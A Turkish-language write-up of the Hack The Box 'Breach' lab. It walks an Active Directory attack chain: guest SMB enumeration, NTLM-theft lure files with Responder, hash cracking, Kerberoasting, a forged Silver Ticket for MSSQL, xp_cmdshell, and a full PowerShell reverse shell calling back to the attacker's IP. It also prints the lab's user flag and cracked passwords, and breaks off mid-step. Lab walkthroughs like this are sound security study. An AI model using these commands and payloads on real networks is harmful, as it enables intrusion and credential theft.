---
title: "Hack The Box — Breach Writeup"
date: "2026-12-02"
tags: ["Active Directory", "Responder", "NTLM Theft", "Kerberoasting", "Silver Ticket", "MSSQL", "GodPotato", "Privilege Escalation"]
excerpt: "Null/guest SMB oturumuyla yapılan keşfin ardından NTLM Theft + Responder kombosuyla bir domain kullanıcısının hash'inin ele geçirilmesi, Kerberoasting ile svc_mssql hesabının kırılması, bu hesabın NT hash'iyle sahte bir Silver Ticket üretilerek MSSQL'de sysadmin yetkisi kazanılması ve son olarak SeImpersonatePrivilege üzerinden GodPotato ile NT AUTHORITY\\SYSTEM'e yükselinmesi."
read: "16 dk"
---

Breach makinesi klasik bir Active Directory senaryosu. Web tarafında ciddi bir şey yok; asıl giriş noktası SMB üzerinden null/guest oturumla yapılan keşif ve bir **NTLM credential theft** saldırısı. Ele geçirilen domain kullanıcısıyla bir servis hesabı Kerberoast edilip kırılıyor, bu servis hesabının NT hash'i kullanılarak **MSSQLSvc** için sahte bir Silver Ticket üretiliyor ve MSSQL üzerinden `xp_cmdshell` ile komut çalıştırma elde ediliyor. Son adımda `SeImpersonatePrivilege` zafiyeti **GodPotato** ile kötüye kullanılarak SYSTEM yetkisine ulaşılıyor.

---

## 1. Keşif

```bash
nmap -sV -sC -p- --min-rate 5000 10.129.141.79 -oN nmap.txt
```

```text
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
80/tcp    open  http          Microsoft IIS httpd 10.0
| http-methods:
|_  Potentially risky methods: TRACE
|_http-server-header: Microsoft-IIS/10.0
|_http-title: IIS Windows Server
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-02 09:23:32Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: breach.vl, Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: breach.vl, Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped
3389/tcp  open  ms-wbt-server Microsoft Terminal Services
| rdp-ntlm-info:
|   Target_Name: BREACH
|   NetBIOS_Domain_Name: BREACH
|   NetBIOS_Computer_Name: BREACHDC
|   DNS_Domain_Name: breach.vl
|   DNS_Computer_Name: BREACHDC.breach.vl
|   DNS_Tree_Name: breach.vl
|   Product_Version: 10.0.20348
|_  System_Time: 2026-12-02T09:24:22+00:00
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
9389/tcp  open  mc-nmf        .NET Message Framing
49664/tcp open  msrpc         Microsoft Windows RPC
49667/tcp open  msrpc         Microsoft Windows RPC
49677/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
49921/tcp open  msrpc         Microsoft Windows RPC
Service Info: Host: BREACHDC; OS: Windows; CPE: cpe:/o:microsoft:windows
```

Klasik bir Domain Controller profili: DNS, Kerberos, LDAP, SMB, RDP, WinRM. RDP banner'ından domain ve hostname bilgisini alıyoruz: `breach.vl` / `BREACHDC`.

```bash
nxc smb 10.129.141.79 --generate-hosts-file hosts
echo "10.129.141.79 breach.vl BREACHDC.breach.vl BREACHDC" >> /etc/hosts
```

**Neden:** Kerberos ve LDAP işlemlerinin düzgün çalışması için hedefi hostname/FQDN ile çözümlememiz gerekiyor; IP üzerinden yapılan Kerberos istekleri genelde başarısız olur.

```bash
feroxbuster -u http://breach.vl -w /usr/share/wordlists/seclists/Discovery/Web-Content/raft-medium-directories-lowercase.txt
```

Web tarafında anlamlı bir sonuç çıkmadı (sadece varsayılan IIS sayfası), bu yüzden odağı SMB'ye kaydırdık.

---

## 2. SMB Null/Guest Oturumla Keşif

```bash
nxc smb 10.129.141.79 -u guest -p '' --users
nxc smb 10.129.141.79 -u guest -p '' --rid-brute
```

```text
SMB         10.129.141.79   445    BREACHDC         498: BREACH\Enterprise Read-only Domain Controllers (SidTypeGroup)
SMB         10.129.141.79   445    BREACHDC         500: BREACH\Administrator (SidTypeUser)
SMB         10.129.141.79   445    BREACHDC         501: BREACH\Guest (SidTypeUser)
SMB         10.129.141.79   445    BREACHDC         502: BREACH\krbtgt (SidTypeUser)
SMB         10.129.141.79   445    BREACHDC         512: BREACH\Domain Admins (SidTypeGroup)
SMB         10.129.141.79   445    BREACHDC         1000: BREACH\BREACHDC$ (SidTypeUser)
SMB         10.129.141.79   445    BREACHDC         1101: BREACH\DnsAdmins (SidTypeAlias)
SMB         10.129.141.79   445    BREACHDC         1102: BREACH\DnsUpdateProxy (SidTypeGroup)
SMB         10.129.141.79   445    BREACHDC         1103: BREACH\SQLServer2005SQLBrowserUser$BREACHDC (SidTypeAlias)
SMB         10.129.141.79   445    BREACHDC         1104: BREACH\staff (SidTypeGroup)
SMB         10.129.141.79   445    BREACHDC         1105: BREACH\Claire.Pope (SidTypeUser)
SMB         10.129.141.79   445    BREACHDC         1106: BREACH\Julia.Wong (SidTypeUser)
SMB         10.129.141.79   445    BREACHDC         1107: BREACH\Hilary.Reed (SidTypeUser)
SMB         10.129.141.79   445    BREACHDC         1108: BREACH\Diana.Pope (SidTypeUser)
SMB         10.129.141.79   445    BREACHDC         1109: BREACH\Jasmine.Price (SidTypeUser)
SMB         10.129.141.79   445    BREACHDC         1110: BREACH\George.Williams (SidTypeUser)
SMB         10.129.141.79   445    BREACHDC         1111: BREACH\Lawrence.Kaur (SidTypeUser)
SMB         10.129.141.79   445    BREACHDC         1112: BREACH\Jasmine.Slater (SidTypeUser)
SMB         10.129.141.79   445    BREACHDC         1113: BREACH\Hugh.Watts (SidTypeUser)
SMB         10.129.141.79   445    BREACHDC         1114: BREACH\Christine.Bruce (SidTypeUser)
SMB         10.129.141.79   445    BREACHDC         1115: BREACH\svc_mssql (SidTypeUser)
```

**Neden:** `guest` hesabı boş parolayla null session açabiliyor (Null Auth açık). Normal şartlarda guest'in kullanıcı listeleme yetkisi olmasa bile `--rid-brute` ile RID'leri tek tek deneyerek (500'den itibaren) domain'deki tüm kullanıcı ve grupları (SidTypeUser / SidTypeGroup) çıkarabiliyoruz. Burada dikkat çeken en önemli hesap: `svc_mssql` — ileride Kerberoasting için hedefimiz olacak.

```bash
nxc smb 10.129.141.79 -u guest -p '' --shares
```

```text
Share           Permissions     Remark
-----           -----------     ------
ADMIN$                          Remote Admin
C$                              Default share
IPC$            READ            Remote IPC
NETLOGON                        Logon server share
share           READ,WRITE
SYSVOL                          Logon server share
Users           READ
```

**Neden önemli:** `share` paylaşımının **guest için READ,WRITE** olması kritik — buraya dosya bırakabiliyoruz, bu bize bir saldırı yüzeyi açıyor.

```bash
smbclient //10.129.141.79/share -U 'guest%'
```

```text
smb: \> ls
  finance                             D        0
  software                            D        0
  transfer                            D        0

smb: \> cd transfer
smb: \transfer\> ls
  claire.pope                         D        0
  diana.pope                          D        0
  julia.wong                          D        0
```

Her kullanıcının kendine ait bir klasörü var ama klasör bazlı ACL nedeniyle içine `get` ile dosya çekemiyoruz. Doğrudan dosya okuyamadığımız için kimlik bilgisi toplamak üzere farklı bir yola gitmemiz gerekiyor.

---

## 3. NTLM Theft — Responder + Lure Dosyaları

`share` paylaşımına yazma iznimiz olduğu için, kullanıcıları kimlik doğrulaması yapmaya "kandıracak" dosyalar bırakıp Responder ile bu kimlik doğrulamasını yakalayabiliriz.

**Responder'ı dinlemeye al:**
```bash
responder -I tun0
```

**ntlm_theft ile çeşitli dosya türlerinde "lure" (yem) dosyaları üret:**
```bash
python3 ntlm_theft.py -g all -s 10.10.14.24 --filename testing
```

```text
Created: testing/testing.scf (BROWSE TO FOLDER)
Created: testing/testing-(url).url (BROWSE TO FOLDER)
Created: testing/testing-(icon).url (BROWSE TO FOLDER)
Created: testing/testing.lnk (BROWSE TO FOLDER)
Created: testing/testing.rtf (OPEN)
Created: testing/testing-(stylesheet).xml (OPEN)
Created: testing/testing-(fulldocx).xml (OPEN)
Created: testing/testing.htm (OPEN FROM DESKTOP WITH CHROME, IE OR EDGE)
Created: testing/testing-(handler).htm (OPEN FROM DESKTOP WITH CHROME, IE OR EDGE)
Created: testing/testing-(includepicture).docx (OPEN)
Created: testing/testing-(remotetemplate).docx (OPEN)
Created: testing/testing-(frameset).docx (OPEN)
Created: testing/testing-(externalcell).xlsx (OPEN)
Created: testing/testing.wax (OPEN)
Created: testing/testing.m3u (OPEN IN WINDOWS MEDIA PLAYER ONLY)
Created: testing/testing.asx (OPEN)
Created: testing/testing.jnlp (OPEN)
Created: testing/testing.application (DOWNLOAD AND OPEN)
Created: testing/testing.pdf (OPEN AND ALLOW)
Created: testing/zoom-attack-instructions.txt (PASTE TO CHAT)
Created: testing/testing.library-ms (BROWSE TO FOLDER)
Created: testing/Autorun.inf (BROWSE TO FOLDER)
Created: testing/desktop.ini (BROWSE TO FOLDER)
Created: testing/testing.theme (THEME TO INSTALL)
Created: testing/testing.bat (BROWSE TO FOLDER)
Generation Complete.
```

**Neden:** `.scf`, `.url`, `.lnk`, `.docx` (remote template / includepicture), `.library-ms` gibi dosya türleri, Windows Gezgini onları sadece listelerken veya bir kullanıcı açtığında arka planda bizim SMB sunucumuza (Responder) bir NTLM kimlik doğrulama isteği gönderiyor. Tek bir dosya türüne güvenmek yerine `-g all` ile olabildiğince çok vektör üretip şansı artırıyoruz.

**Üretilen dosyaları `share\transfer` dizinine yüklüyoruz:**
```bash
smbclient //BREACHDC.breach.vl/share -U 'guest%'
```

```text
smb: \> cd transfer
smb: \transfer\> prompt off
smb: \transfer\> mput *
putting file testing.odt as \transfer\testing.odt
putting file testing.htm as \transfer\testing.htm
putting file testing-(handler).htm as \transfer\testing-(handler).htm
putting file testing.rtf as \transfer\testing.rtf
putting file testing-(fulldocx).xml as \transfer\testing-(fulldocx).xml
putting file testing.wax as \transfer\testing.wax
putting file testing-(icon).url as \transfer\testing-(icon).url
putting file testing-(url).url as \transfer\testing-(url).url
putting file Autorun.inf as \transfer\Autorun.inf
putting file testing.jnlp as \transfer\testing.jnlp
putting file testing.scf as \transfer\testing.scf
putting file testing-(frameset).docx as \transfer\testing-(frameset).docx
putting file testing.m3u as \transfer\testing.m3u
putting file testing.bat as \transfer\testing.bat
putting file desktop.ini as \transfer\desktop.ini
putting file zoom-attack-instructions.txt as \transfer\zoom-attack-instructions.txt
putting file testing.application as \transfer\testing.application
putting file testing-(remotetemplate).docx as \transfer\testing-(remotetemplate).docx
putting file testing.theme as \transfer\testing.theme
putting file testing-(externalcell).xlsx as \transfer\testing-(externalcell).xlsx
putting file testing.library-ms as \transfer\testing.library-ms
putting file testing.pdf as \transfer\testing.pdf
putting file testing.asx as \transfer\testing.asx
putting file testing-(includepicture).docx as \transfer\testing-(includepicture).docx
putting file testing.lnk as \transfer\testing.lnk
putting file testing-(stylesheet).xml as \transfer\testing-(stylesheet).xml
```

Kısa süre sonra Responder'da bir domain kullanıcısının NetNTLMv2 hash'i düştü:

```text
[SMB] NTLMv2-SSP Client   : 10.129.141.79
[SMB] NTLMv2-SSP Username : BREACH\Julia.Wong
[SMB] NTLMv2-SSP Hash     : Julia.Wong::BREACH:7e6f446225b3ce9d:171270D585CD9A2B7140106480A6372B:010100000000000000C6BED91782DD01A9DC3741FF8C3FA600000000020008005A0054003900320001001E00570049004E002D0030005600520058004B00460035004A00570030004E0004003400570049004E002D0030005600520058004B00460035004A00570030004E002E005A005400390032002E004C004F00430041004C00030014005A005400390032002E004C004F00430041004C00050014005A005400390032002E004C004F00430041004C000700080000C6BED91782DD0106000400020000000800300030000000000000000100000000200000FECF2C3201790E2436988EF58B658F6D52992F1341E24C8D7B9478D88E4B881D0A001000000000000000000000000000000000000900200063006900660073002F00310030002E00310030002E00310034002E00320034000000000000000000
```

---

## 4. Hash Kırma ve Doğrulama

```bash
hashcat -m 5600 julia.hash /usr/share/wordlists/rockyou.txt
```

```text
JULIA.WONG::BREACH:7e6f446225b3ce9d:171270d585cd9a2b7140106480a6372b:010100000000000000c6bed91782dd01a9dc3741ff8c3fa600000000020008005a0054003900320001001e00570049004e002d0030005600520058004b00460035004a00570030004e0004003400570049004e002d0030005600520058004b00460035004a00570030004e002e005a005400390032002e004c004f00430041004c00030014005a005400390032002e004c004f00430041004c00050014005a005400390032002e004c004f00430041004c000700080000c6bed91782dd0106000400020000000800300030000000000000000100000000200000fecf2c3201790e2436988ef58b658f6d52992f1341e24c8d7b9478d88e4b881d0a001000000000000000000000000000000000000900200063006900660073002f00310030002e00310030002e00310034002e00320034000000000000000000:Computer1

Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 5600 (NetNTLMv2)
Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
```

**Neden `-m 5600`:** NetNTLMv2 hash formatı bu mod ile temsil edilir; hashcat'in auto-detect özelliği de aynı sonucu teyit etti. Kırılan parola: **`Computer1`**.

```bash
nxc smb 10.129.141.79 -u julia.wong -p Computer1
nxc rdp 10.129.141.79 -u julia.wong -p Computer1
nxc mssql BREACHDC.breach.vl -u Julia.Wong -p Computer1
```

```text
SMB         10.129.141.79   445    BREACHDC         [+] breach.vl\julia.wong:Computer1
RDP         10.129.141.79   3389   BREACHDC         [+] breach.vl\julia.wong:Computer1
MSSQL       10.129.141.79   1433   BREACHDC         [+] breach.vl\Julia.Wong:Computer1
```

Üçü de geçerli — `julia.wong:Computer1` credential'ı domain genelinde kullanılabilir durumda (WinRM'de geçersiz).

---

## 5. User Flag

```bash
smbclient //10.129.141.79/share -U 'Julia.Wong%Computer1'
```

```text
smb: \> cd transfer
smb: \transfer\> ls
  .                                   D        0
  ..                                  D        0
  julia.wong                          D        0
smb: \transfer\> cd julia.wong
smb: \transfer\julia.wong\> ls
  user.txt                            A       32
smb: \transfer\julia.wong\> get user.txt
getting file \transfer\julia.wong\user.txt of size 32 as user.txt
```

```bash
cat user.txt
```

```text
55d33e52bc5fa7a687b9f0dcfa103dda
```

---

## 6. BloodHound ile Yol Haritası

```bash
bloodhound-python -u julia.wong -p 'Computer1' -d breach.vl -v --zip -c All -dc BREACHDC.breach.vl -ns 10.129.141.79
```

```text
INFO: Found AD domain: breach.vl
INFO: Found 1 domains
INFO: Found 1 computers
INFO: Found 15 users
INFO: Found 54 groups
INFO: Found 2 gpos
INFO: Found 2 ous
INFO: Found 19 containers
INFO: Found 0 trusts
INFO: Compressing output into 20261202045749_bloodhound.zip
```

**Neden:** Derlenen veride Julia.Wong'dan doğrudan bir ACL/outbound privilege escalation yolu çıkmadı. Bu da sıradaki adımın domain nesne ilişkilerinden değil, servis hesaplarının **Kerberoasting**'e açık olmasından geçtiğini gösteriyor.

---

## 7. Kerberoasting — svc_mssql

```bash
nxc ldap BREACHDC.breach.vl -u Julia.Wong -p Computer1 --kerberoast kerberoasting
```

```text
LDAP        10.129.141.79   389    BREACHDC         [+] breach.vl\Julia.Wong:Computer1
LDAP        10.129.141.79   389    BREACHDC         [*] Skipping disabled account: krbtgt
LDAP        10.129.141.79   389    BREACHDC         [*] Total of records returned 1
LDAP        10.129.141.79   389    BREACHDC         [*] sAMAccountName: svc_mssql, memberOf: [], pwdLastSet: 2022-02-17 05:43:08.106169, lastLogon: 2026-12-02 04:24:01.784313
LDAP        10.129.141.79   389    BREACHDC         $krb5tgs$23$*svc_mssql$BREACH.VL$breach.vl\svc_mssql*$5c07f21f4ec71f08edb006c600ec2e65$6cab4a40c45fb1151d81282a4008d48b607ca08ede93b02b1344e93e1052962eca06fbc9f5fb04ccc9238af22ca7f15fd2731e94953512a836e6951ef1e1dc61341acd6bc8abe04b4dc8e622bd479e801d876c0829159d8d18b3afab2348bca5e412d54a0d98974e03f5158a8627bfcb22a9d9b033a3f5c831892d3710e363ed577167183d3ab191cf62883d7e522609313104a8a97c23b4168d18566787a00cebfad63cb19b9cb5c591840201b08d7bc89462d87c9b2ba923fd0e18c9742107c47604e8684e2beb140fb6cdc90f81a31c3e7e6f3f66c61699135238763309db8ea42ad83fe3e31324354a9bc61050ad2aef0aeb9e95d3b2b2d84f02bb6314b9fe8c8be676b0cac1f65374bcee6bebd9f5fcc4095c306c573ad47e20c0bea28cfcb0ac085990fe1b4bf2bded8c06db0336a86628823024eecc5fdb8033d0786fda7179121e5ec914f0ddd2be62746c7faaad3f6051f6c49dc8a9442179c2d9e4f75eb2fe1a369b398da2ce80e8ec00963b6cfd43d525048496bfda1d68ca29e196a7aef556eab2de6e9130869e85fe72836ef11a85e0d3c369413741e40bb83e0c84c52cb9514516a48a6be4939e73512c3517653a9b58156d2ded0c308bf63b11b76b38b5c9edfc44c916b94b921a6f428699970e81a6b27b1ae1b5d09314060e557143da888b1e9de2ca41564f2392fa68983a9bc6a3ad2ec330c1a863d6c1e74225e0529b85479c015e37c01b62035a963b41b02855a68b1d3ab36ca07d9dea3ed9446b3cf25efea7642dce6e5b85bdd5167dc45b764dad6e91520fb577ae5447aca6b6fa0fc1bb480cb8f27c20df34e980896311cc8225e40f7c681e7eaa7120eb521614662fbbf2200a53a7a0b865965cabadd73f7e22e9e093e81e4db82d386ed1c9604d00b3f520c405da63f45220ff8499595928dd3d00634ccfd029bac519107bcc35e474b8a7879ee91d4af50006842208b2243ffe5d85819ea77d8440e0ae27c27da3509a9b74ad4e4f2d4a5081ffd8dfcc24c5972713266fa00f62bd071c6b1957dbbe5a17ec2727aeba733acd0a7a9be22c817e6e911d89e91117839d4caa602f6f214e53afc9936e7d60b1997826933481993bc6c0adc4172ee29f7aeb89a32272897d38565856b13b0cae21fed8dda6278e42aa3db476220b119e0b131b06b713e2e5f99c2029b5e42e9a5033293a18fddcf1d54a159749d1ec675a683a95aeb1856b849666ce43f702de754ca473814d1e243aace44fcb52fb7bfc908a17a58c40e5cda2214f4887627376ea6e58fb83945a10fb4b526859a0d6605ea5bec6f8a6b87f3ffaacfd12a68d3794943fe2aee641913cab3eb943b94aa528da1d9d571e39f35cca55cbe83be9f89ec9e521926f0370f103d4289e13d3e0b82c6b2b9b1c5d82cc5e14ce4cbfb47d092ddf04cbe0cde3c455e0c2280cc7f301803a0b589e61ace77d4597b25f8505a9
```

**Neden:** SPN'si set edilmiş servis hesapları (burada `svc_mssql`, MSSQL servisini çalıştıran hesap) için herhangi bir domain kullanıcısı bir TGS bileti isteyebilir; bu bilet, hesabın parolasının NT hash'iyle şifrelenmiş olduğundan offline kırılabilir.

```bash
hashcat svc_mssql.hash /usr/share/wordlists/rockyou.txt
```

```text
$krb5tgs$23$*svc_mssql$BREACH.VL$breach.vl\svc_mssql*$5c07f21f4ec71f08edb006c600ec2e65$6cab4a40c45fb1151d81282a4008d48b607ca08ede93b02b1344e93e1052962eca06fbc9f5fb04ccc9238af22ca7f15fd2731e94953512a836e6951ef1e1dc61341acd6bc8abe04b4dc8e622bd479e801d876c0829159d8d18b3afab2348bca5e412d54a0d98974e03f5158a8627bfcb22a9d9b033a3f5c831892d3710e363ed577167183d3ab191cf62883d7e522609313104a8a97c23b4168d18566787a00cebfad63cb19b9cb5c591840201b08d7bc89462d87c9b2ba923fd0e18c9742107c47604e8684e2beb140fb6cdc90f81a31c3e7e6f3f66c61699135238763309db8ea42ad83fe3e31324354a9bc61050ad2aef0aeb9e95d3b2b2d84f02bb6314b9fe8c8be676b0cac1f65374bcee6bebd9f5fcc4095c306c573ad47e20c0bea28cfcb0ac085990fe1b4bf2bded8c06db0336a86628823024eecc5fdb8033d0786fda7179121e5ec914f0ddd2be62746c7faaad3f6051f6c49dc8a9442179c2d9e4f75eb2fe1a369b398da2ce80e8ec00963b6cfd43d525048496bfda1d68ca29e196a7aef556eab2de6e9130869e85fe72836ef11a85e0d3c369413741e40bb83e0c84c52cb9514516a48a6be4939e73512c3517653a9b58156d2ded0c308bf63b11b76b38b5c9edfc44c916b94b921a6f428699970e81a6b27b1ae1b5d09314060e557143da888b1e9de2ca41564f2392fa68983a9bc6a3ad2ec330c1a863d6c1e74225e0529b85479c015e37c01b62035a963b41b02855a68b1d3ab36ca07d9dea3ed9446b3cf25efea7642dce6e5b85bdd5167dc45b764dad6e91520fb577ae5447aca6b6fa0fc1bb480cb8f27c20df34e980896311cc8225e40f7c681e7eaa7120eb521614662fbbf2200a53a7a0b865965cabadd73f7e22e9e093e81e4db82d386ed1c9604d00b3f520c405da63f45220ff8499595928dd3d00634ccfd029bac519107bcc35e474b8a7879ee91d4af50006842208b2243ffe5d85819ea77d8440e0ae27c27da3509a9b74ad4e4f2d4a5081ffd8dfcc24c5972713266fa00f62bd071c6b1957dbbe5a17ec2727aeba733acd0a7a9be22c817e6e911d89e91117839d4caa602f6f214e53afc9936e7d60b1997826933481993bc6c0adc4172ee29f7aeb89a32272897d38565856b13b0cae21fed8dda6278e42aa3db476220b119e0b131b06b713e2e5f99c2029b5e42e9a5033293a18fddcf1d54a159749d1ec675a683a95aeb1856b849666ce43f702de754ca473814d1e243aace44fcb52fb7bfc908a17a58c40e5cda2214f4887627376ea6e58fb83945a10fb4b526859a0d6605ea5bec6f8a6b87f3ffaacfd12a68d3794943fe2aee641913cab3eb943b94aa528da1d9d571e39f35cca55cbe83be9f89ec9e521926f0370f103d4289e13d3e0b82c6b2b9b1c5d82cc5e14ce4cbfb47d092ddf04cbe0cde3c455e0c2280cc7f301803a0b589e61ace77d4597b25f8505a9:Trustno1

Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 13100 (Kerberos 5, etype 23, TGS-REP)
Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
```

Mod `13100` (Kerberos 5, etype 23, TGS-REP) hashcat tarafından otomatik tespit edildi. Kırılan parola: **`Trustno1`**.

```bash
nxc smb BREACHDC.breach.vl -u svc_mssql -p Trustno1
nxc winrm BREACHDC.breach.vl -u svc_mssql -p Trustno1
nxc rdp BREACHDC.breach.vl -u svc_mssql -p Trustno1
nxc mssql BREACHDC.breach.vl -u svc_mssql -p Trustno1
```

```text
SMB         10.129.141.79   445    BREACHDC         [+] breach.vl\svc_mssql:Trustno1
WINRM       10.129.141.79   5985   BREACHDC         [-] breach.vl\svc_mssql:Trustno1
RDP         10.129.141.79   3389   BREACHDC         [+] breach.vl\svc_mssql:Trustno1
MSSQL       10.129.141.79   1433   BREACHDC         [+] breach.vl\svc_mssql:Trustno1
```

`svc_mssql:Trustno1` SMB, RDP ve MSSQL üzerinde geçerli; WinRM'de geçersiz.

---

## 8. MSSQL'e İlk Bağlantı — Yetki Sınırı

```bash
impacket-mssqlclient svc_mssql@10.129.141.79 -windows-auth
```

```text
[*] Encryption required, switching to TLS
[*] ACK: Result: 1 - Microsoft SQL Server 2019 RTM (15.0.2000)
SQL (BREACH\svc_mssql  guest@master)> enum_logins
name            type_desc       is_disabled   sysadmin   securityadmin   serveradmin   setupadmin   processadmin   diskadmin   dbcreator   bulkadmin
-------------   -------------   -----------   --------   -------------   -----------   ----------   ------------   ---------   ---------   ---------
sa              SQL_LOGIN                 1          1               0             0            0              0           0           0           0
BUILTIN\Users   WINDOWS_GROUP             0          0               0             0            0              0           0           0           0
```

`svc_mssql` olarak sadece `guest@master` context'indeyiz — `sysadmin` değiliz, bu yüzden `xp_cmdshell` çalıştıramıyoruz. `sa` hesabı `sysadmin` ama devre dışı (`is_disabled:1`). Asıl fırsat şu: `svc_mssql`, MSSQL servisinin **SPN sahibi** olan hesap — yani onun NT hash'iyle bu servise özel sahte bir bilet (**Silver Ticket**) üretebiliyoruz.

---

## 9. Silver Ticket ile Sysadmin Yetkisi

**Adım 1 - Parolanın NT hash'ini hesapla:**
```bash
python3 -c 'import hashlib; print(hashlib.new("md4", "Trustno1".encode("utf-16le")).hexdigest())'
```
```text
69596c7aa1e8daee17f8e78870e25a5c
```

**Adım 2 - `MSSQLSvc` SPN'i için sahte bir TGS (Silver Ticket) üret:**
```bash
impacket-ticketer -nthash 69596c7aa1e8daee17f8e78870e25a5c -domain-sid S-1-5-21-2330692793-3312915120-706255856 -domain breach.vl -spn MSSQLSvc/breachdc.breach.vl:1433 -user-id 500 Administrator
```

```text
[*] Creating basic skeleton ticket and PAC Infos
[*] Customizing ticket for breach.vl/Administrator
[*] 	PAC_LOGON_INFO
[*] 	PAC_CLIENT_INFO_TYPE
[*] 	EncTicketPart
[*] 	EncTGSRepPart
[*] Signing/Encrypting final ticket
[*] 	PAC_SERVER_CHECKSUM
[*] 	PAC_PRIVSVR_CHECKSUM
[*] 	EncTicketPart
[*] 	EncTGSRepPart
[*] Saving ticket in Administrator.ccache
```

**Neden:** Bir Silver Ticket, tek bir servisin hash'ini bilerek o servise özel sahte bir bilet üretmemizi sağlar; KDC'ye hiç gitmeden, doğrudan `Administrator` kimliğiyle **MSSQL servisine** kimlik doğrulayabiliriz. `-user-id 500` ile biletin içindeki RID'i Administrator'a sabitliyoruz.

**Adım 3 - Bileti kullan:**
```bash
export KRB5CCNAME=./Administrator.ccache
impacket-mssqlclient -no-pass -k BREACHDC.breach.vl
```

```text
[*] ACK: Result: 1 - Microsoft SQL Server 2019 RTM (15.0.2000)
SQL (BREACH\Administrator  dbo@master)> enum_logins
name                                 type_desc       is_disabled   sysadmin   securityadmin   serveradmin   setupadmin   processadmin   diskadmin   dbcreator   bulkadmin
----------------------------------   -------------   -----------   --------   -------------   -----------   ----------   ------------   ---------   ---------   ---------
sa                                   SQL_LOGIN                 1          1               0             0            0              0           0           0           0
BREACH\Administrator                 WINDOWS_LOGIN             0          1               0             0            0              0           0           0           0
NT SERVICE\SQLWriter                 WINDOWS_LOGIN             0          1               0             0            0              0           0           0           0
NT SERVICE\Winmgmt                   WINDOWS_LOGIN             0          1               0             0            0              0           0           0           0
NT Service\MSSQL$SQLEXPRESS          WINDOWS_LOGIN             0          1               0             0            0              0           0           0           0
BUILTIN\Users                        WINDOWS_GROUP             0          0               0             0            0              0           0           0           0
NT AUTHORITY\SYSTEM                  WINDOWS_LOGIN             0          0               0             0            0              0           0           0           0
NT SERVICE\SQLTELEMETRY$SQLEXPRESS   WINDOWS_LOGIN             0          0               0             0            0              0           0           0           0
```

Artık `BREACH\Administrator` context'inde ve `sysadmin:1` yetkisindeyiz.

---

## 10. xp_cmdshell ve Reverse Shell

```sql
EXEC xp_cmdshell whoami
```
```text
ERROR(BREACHDC\SQLEXPRESS): Line 1: SQL Server blocked access to procedure 'sys.xp_cmdshell' of component 'xp_cmdshell' because this component is turned off as part of the security configuration for this server.
```

```sql
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
EXEC xp_cmdshell whoami
```

```text
output
----------------
breach\svc_mssql
NULL
```

**Neden:** MSSQL `sysadmin` yetkisiyle `xp_cmdshell` aktive edilip OS komutu çalıştırılabiliyor; ancak komutlar işletim sistemi seviyesinde MSSQL servis hesabı (`svc_mssql`) bağlamında yürütülüyor — Windows login'in Administrator olması bunu değiştirmiyor.

```sql
EXEC xp_cmdshell whoami /priv
```

```text
PRIVILEGES INFORMATION
----------------------
Privilege Name                Description                               State
============================= ========================================= ========
SeAssignPrimaryTokenPrivilege Replace a process level token             Disabled
SeIncreaseQuotaPrivilege      Adjust memory quotas for a process        Disabled
SeMachineAccountPrivilege     Add workstations to domain                Disabled
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled
SeManageVolumePrivilege       Perform volume maintenance tasks          Enabled
SeImpersonatePrivilege        Impersonate a client after authentication Enabled
SeCreateGlobalPrivilege       Create global objects                     Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set            Disabled
```

`SeImpersonatePrivilege` etkin — bu, ilerideki privilege escalation adımımızın kapısı.

**Reverse shell payload'ını hazırlıyoruz** (`/tmp/rev.ps1`):

```powershell
$TCPClient = New-Object Net.Sockets.TCPClient('10.10.14.24', 4444);
$NetworkStream = $TCPClient.GetStream();
$StreamWriter = New-Object IO.StreamWriter($NetworkStream);
function WriteToStream ($String) {
  [byte[]]$script:Buffer = 0..$TCPClient.ReceiveBufferSize | % {0};
  $StreamWriter.Write($String + 'SHELL> ');
  $StreamWriter.Flush()
}
WriteToStream '';
while(($BytesRead = $NetworkStream.Read($Buffer, 0, $Buffer.Length)) -gt 0) {
  $Command = ([text.encoding]::UTF8).GetString($Buffer, 0, $BytesRead - 1);
  $Output = try { Invoke-Expression $Command 2>&1 | Out-String } catch { $_ | Out-String }
  WriteToStream ($Output)
}
$StreamWriter.Close()
```

**PowerShell'in beklediği UTF-16LE + base64 formatına çeviriyoruz:**
```bash
iconv -f UTF-8 -t UTF-16LE /tmp/rev.ps1 | base64 -w0
```

```text
